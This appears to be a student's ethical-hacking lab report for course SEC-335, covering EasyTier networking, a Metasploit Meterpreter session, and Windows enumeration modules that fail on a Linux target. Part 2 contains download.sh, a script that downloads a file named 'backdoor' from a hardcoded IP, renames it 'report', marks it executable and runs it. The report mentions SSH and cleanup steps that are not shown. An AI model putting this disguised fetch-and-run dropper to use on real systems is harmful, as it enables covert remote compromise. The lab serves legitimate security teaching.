<html>
<body>
<!--StartFragment--><html><head></head><body><div><div></div><div><div><div><div><pre dir="ltr"><code># SEC-335 — Ethical Hacking Lab

**Student:** Christopher Lavalette  
**Course:** SEC-335  
**Environment:** Kali Linux / Linux Container  
**Tools:** EasyTier, Metasploit Framework, Meterpreter, SSH, Linux Utilities

---

## Lab Overview

This lab demonstrates practical penetration-testing techniques in an isolated Linux environment. The exercises cover virtual networking, remote file delivery, Meterpreter access, operating-system-specific enumeration, SSH authentication testing, and environment restoration.

### Learning Objectives

- Configure EasyTier networking and establish peer connectivity.
- Understand remote file delivery over HTTP.
- Examine executable file permissions and filename changes during transfers.
- Verify remote access through Metasploit and Meterpreter.
- Test enumeration module compatibility against a Linux target.
- Establish SSH access using Metasploit.
- Restore the testing environment and remove testing artifacts.

---

# Part 1 — EasyTier Installation and Network Configuration

## Objective

Configure EasyTier to establish virtual network connectivity between the testing machine and target container.

### Obtain and Install the EasyTier Service

The service file `christopher-lavalette-easyteir.service` was obtained and moved into the appropriate systemd service directory.

This allows EasyTier to operate as a managed background service rather than requiring manual execution.

&lt;img src="https://github.com/user-attachments/assets/6ca783ab-fbd0-488b-b474-e05df3afd0e8" alt="EasyTier service file acquisition and placement" /&gt;

### Verify Peer Connectivity

The `easytier-cli` utility was used to inspect the network and verify the connected peers.

&lt;img width="2547" height="780" alt="EasyTier peer connectivity" src="https://github.com/user-attachments/assets/ae56cfc4-3675-47a4-889f-48c762b9464d" /&gt;

**Results:** Both EasyTier peers were successfully established, providing the virtual network connectivity required for subsequent lab exercises.

---

# Part 2 — Backdoor Creation and Remote Payload Delivery

## Objective

Examine remote file delivery, executable permissions, and remote-access verification within the isolated testing environment.

### Create the Backdoor File

A file named `backdoor` was created on the testing system and prepared for HTTP delivery.

&lt;img width="1855" height="921" alt="Creation of the backdoor file" src="https://github.com/user-attachments/assets/a255a170-6841-4c2b-9c4e-6f13cf56e03b" /&gt;

### Create the Download Script

A shell script named `download.sh` was created to retrieve the remotely hosted file.

The script demonstrates:

- `wget` — Retrieves files over HTTP.
- `-O report` — Specifies the destination filename.
- `$?` — Checks the exit status of the previous command.
- `chmod +x` — Changes executable permissions.
- `if/else` — Handles successful and unsuccessful download attempts.

### Download Script

```bash
#!/bin/bash

echo "[+] Downloading report..."
wget http://184.171.154.63:8080/backdoor -O report

if [ $? -eq 0 ]; then
    echo "[+] Download complete."
    chmod +x report
    echo "[+] Opening report..."
    ./report
else
    echo "[-] Download failed."
fi</code></pre></div></div><h3><span>Verify </span><span>File </span><span>Delivery </span><span>and </span><span>Remote </span><span>Access</span></h3><p><span>The </span><span>following </span><span>screenshot </span><span>documents </span><span>successful </span><span>execution </span><span>of </span><span>the </span><span>download </span><span>script </span><span>and </span><span>the </span><span>resulting </span><span>remote </span><span>session </span><span>displayed </span><span>in </span><span>Metasploit.</span></p><p><span>The </span><span>original </span><span>file </span><span>was </span><span>hosted </span><span>as </span><code><span>backdoor</span></code> <span>and </span><span>received </span><span>under </span><span>the </span><span>filename </span><code><span>report</span></code><span>.</span></p><h3><span>Verify </span><span>the </span><span>Target </span><span>Connection</span></h3><p><span>The </span><span>Meterpreter </span><span>session </span><span>provided </span><span>access </span><span>to </span><span>the </span><span>Linux </span><span>container. </span><span>The </span><span>hostname </span><span>identified </span><span>during </span><span>the </span><span>session </span><span>was </span><code><span>ws-15</span></code><span>.</span></p><p><span><span>Results:</span></span> <span>The </span><span>exercise </span><span>demonstrated </span><span>remote </span><span>file </span><span>delivery </span><span>and </span><span>verified </span><span>access </span><span>to </span><span>the </span><span>target </span><span>environment.</span></p><div></div><h1><span>Part </span><span>3 </span><span>— </span><span>Meterpreter </span><span>Enumeration </span><span>and </span><span>OS </span><span>Compatibility</span></h1><h2><span>Objective</span></h2><p><span>Test </span><span>six </span><span>Windows-specific </span><span>Metasploit </span><span>enumeration </span><span>modules </span><span>against </span><span>a </span><span>Linux </span><span>Meterpreter </span><span>session </span><span>and </span><span>document </span><span>their </span><span>compatibility.</span></p><h3><span>Enumeration </span><span>Results</span></h3><div><div>
Meterpreter Module | Worked on Linux? | Results
-- | -- | --
post/windows/gather/enum_shares | No | Reported no network shares, then failed because Linux Meterpreter does not support the required Windows SID functionality.
post/windows/gather/enum_patches | No | Failed because the Linux session does not support the Windows ExtAPI and WMI queries required for patch enumeration.
post/windows/gather/enum_services | No | Searched for Windows services but found zero matching services on the Linux target.
post/windows/gather/enum_logged_on_users | No | The session lacked the Windows registry and Railgun functionality required for enumeration.
post/windows/gather/enum_applications | No | Attempted Windows-specific application enumeration and returned an empty application list.
post/windows/gather/enum_computers | No | Failed because the Linux target was not part of a Windows domain and could not provide the required domain information.

</div></div><div></div><h1><span>Conclusion</span></h1><p><span>This </span><span>SEC-335 </span><span>lab </span><span>provided </span><span>practical </span><span>experience </span><span>with </span><span>Linux </span><span>networking, </span><span>remote </span><span>file </span><span>delivery, </span><span>Metasploit, </span><span>Meterpreter, </span><span>enumeration, </span><span>SSH </span><span>authentication, </span><span>and </span><span>system </span><span>restoration.</span></p><p><span>The </span><span>exercises </span><span>demonstrated </span><span>the </span><span>importance </span><span>of </span><span>understanding </span><span>how </span><span>network </span><span>connectivity </span><span>is </span><span>established, </span><span>how </span><span>remote </span><span>file </span><span>transfers </span><span>operate, </span><span>and </span><span>how </span><span>remote-access </span><span>tools </span><span>interact </span><span>with </span><span>different </span><span>operating </span><span>systems.</span></p><p><span>One </span><span>of </span><span>the </span><span>most </span><span>significant </span><span>findings </span><span>was </span><span>the </span><span>incompatibility </span><span>of </span><span>Windows-specific </span><span>enumeration </span><span>modules </span><span>with </span><span>the </span><span>Linux </span><span>Meterpreter </span><span>session. </span><span>Although </span><span>Meterpreter </span><span>provides </span><span>a </span><span>consistent </span><span>interface </span><span>across </span><span>platforms, </span><span>individual </span><span>modules </span><span>depend </span><span>on </span><span>operating-system-specific </span><span>functionality.</span></p><p><span>The </span><span>SSH </span><span>exercise </span><span>further </span><span>demonstrated </span><span>the </span><span>importance </span><span>of </span><span>authentication </span><span>security </span><span>and </span><span>proper </span><span>remote-access </span><span>controls.</span></p><p><span>Finally, </span><span>restoring </span><span>the </span><span>container </span><span>reinforced </span><span>the </span><span>responsibility </span><span>of </span><span>an </span><span>ethical </span><span>hacker </span><span>to </span><span>clean </span><span>up </span><span>testing </span><span>artifacts </span><span>and </span><span>return </span><span>systems </span><span>to </span><span>their </span><span>intended </span><span>state.</span></p><p><span><span>Final </span><span>Status:</span></span> <span>Lab </span><span>completed</span><span><br></span><span><span>Evidence:</span></span> <span>Screenshots </span><span>and </span><span>video </span><span>demonstration </span><span>included</span><span><br></span><span><span>Target </span><span>Environment:</span></span> <span>Restored </span><span>after </span><span>testing</span></p><div><div><pre dir="ltr"><code></code></pre></div></div></div></div></div><div></div></body></html><!--EndFragment-->
</body>
</html>